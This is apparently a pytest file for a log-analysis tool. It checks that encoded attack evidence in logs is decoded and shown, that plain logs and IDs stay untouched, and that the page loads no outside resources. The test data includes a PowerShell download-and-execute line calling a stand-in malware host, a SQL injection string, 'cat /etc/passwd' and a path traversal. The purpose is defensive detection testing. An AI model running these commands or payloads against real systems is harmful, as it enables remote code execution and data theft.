"""Readable evidence, and working without internet access."""

from __future__ import annotations

import base64
import re
import time
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from backend.detection import heuristic_analyze
from backend.flags import reveal
from backend.main import app

ROOT = Path(__file__).resolve().parent.parent


def decoded(line: str) -> list[tuple[str, str]]:
    return [(d["encoding"], d["text"]) for d in reveal(line, 5, 1000)]


def b64(text: str, encoding: str = "utf-8") -> str:
    return base64.b64encode(text.encode(encoding)).decode()


def test_long_powershell_command_is_decoded_in_full():
    command = "IEX (New-Object Net.WebClient).DownloadString('http://malware.example/a.ps1') # " + "x" * 300
    line = f"Nov 15 07:00:00 h sudo: COMMAND=/tmp/.x/pwsh -enc {b64(command, 'utf-16-le')}"
    [event] = heuristic_analyze(line, 1)["timeline"]
    assert event["decoded"] == [{"encoding": "Base64", "text": command}]
    assert len(event["evidence"][0]) == 500


def test_url_encoded_attack_is_readable():
    line = '1.2.3.4 - - [15/Nov/2026:07:00:00 +0000] "GET /s?q=1%27%20UNION%20SELECT%20pw HTTP/1.1" 200 5'
    [event] = heuristic_analyze(line, 1)["timeline"]
    assert event["decoded"] == [{"encoding": "URL", "text": "/s?q=1' UNION SELECT pw"}]


def test_nested_encodings():
    assert decoded("x " + b64("cat /etc/passwd".encode().hex())) == [("Base64 → hex", "cat /etc/passwd")]
    assert ("URL → URL", "/../secret") in decoded("GET /%252e%252e%252fsecret")


@pytest.mark.parametrize("sample", ["sample_apache.log", "sample_ssh.log"])
def test_plain_logs_show_nothing_decoded(sample):
    text = (ROOT / "samples" / sample).read_text()
    assert [e["decoded"] for e in heuristic_analyze(text, 1)["timeline"] if e["decoded"]] == []


@pytest.mark.parametrize(
    "text",
    ["S-1-5-21-3463664321-2923530833-3546627382-1000", "{54849625-5478-4994-a5ba-3e3b0328c30d}",
     "Microsoft-Windows-Security-Auditing", "%%2313", "d41d8cd98f00b204e9800998ecf8427e", "20261115070000123456"],
)
def test_ids_and_hashes_are_not_decoded(text):
    assert decoded(text) == []


def test_crafted_line_is_decoded_quickly():
    started = time.perf_counter()
    for unit in ("%41", "QUFB", "41", "%2541 "):
        reveal((unit * 300_000)[:500_000], 5, 1000)
    assert time.perf_counter() - started < 10


def test_page_loads_nothing_from_other_sites():
    client = TestClient(app, base_url="http://localhost")
    page = client.get("/")
    assert "http" not in page.headers["content-security-policy"]
    assert not re.search(r'(src|href)="https?://', page.text)
    css = client.get("/assets/styles.css").text
    fonts = re.findall(r'url\("(fonts/[^"]+)"\)', css)
    assert len(fonts) == 4
    for font in fonts:
        assert client.get(f"/assets/{font}").content[:4] == b"wOF2"
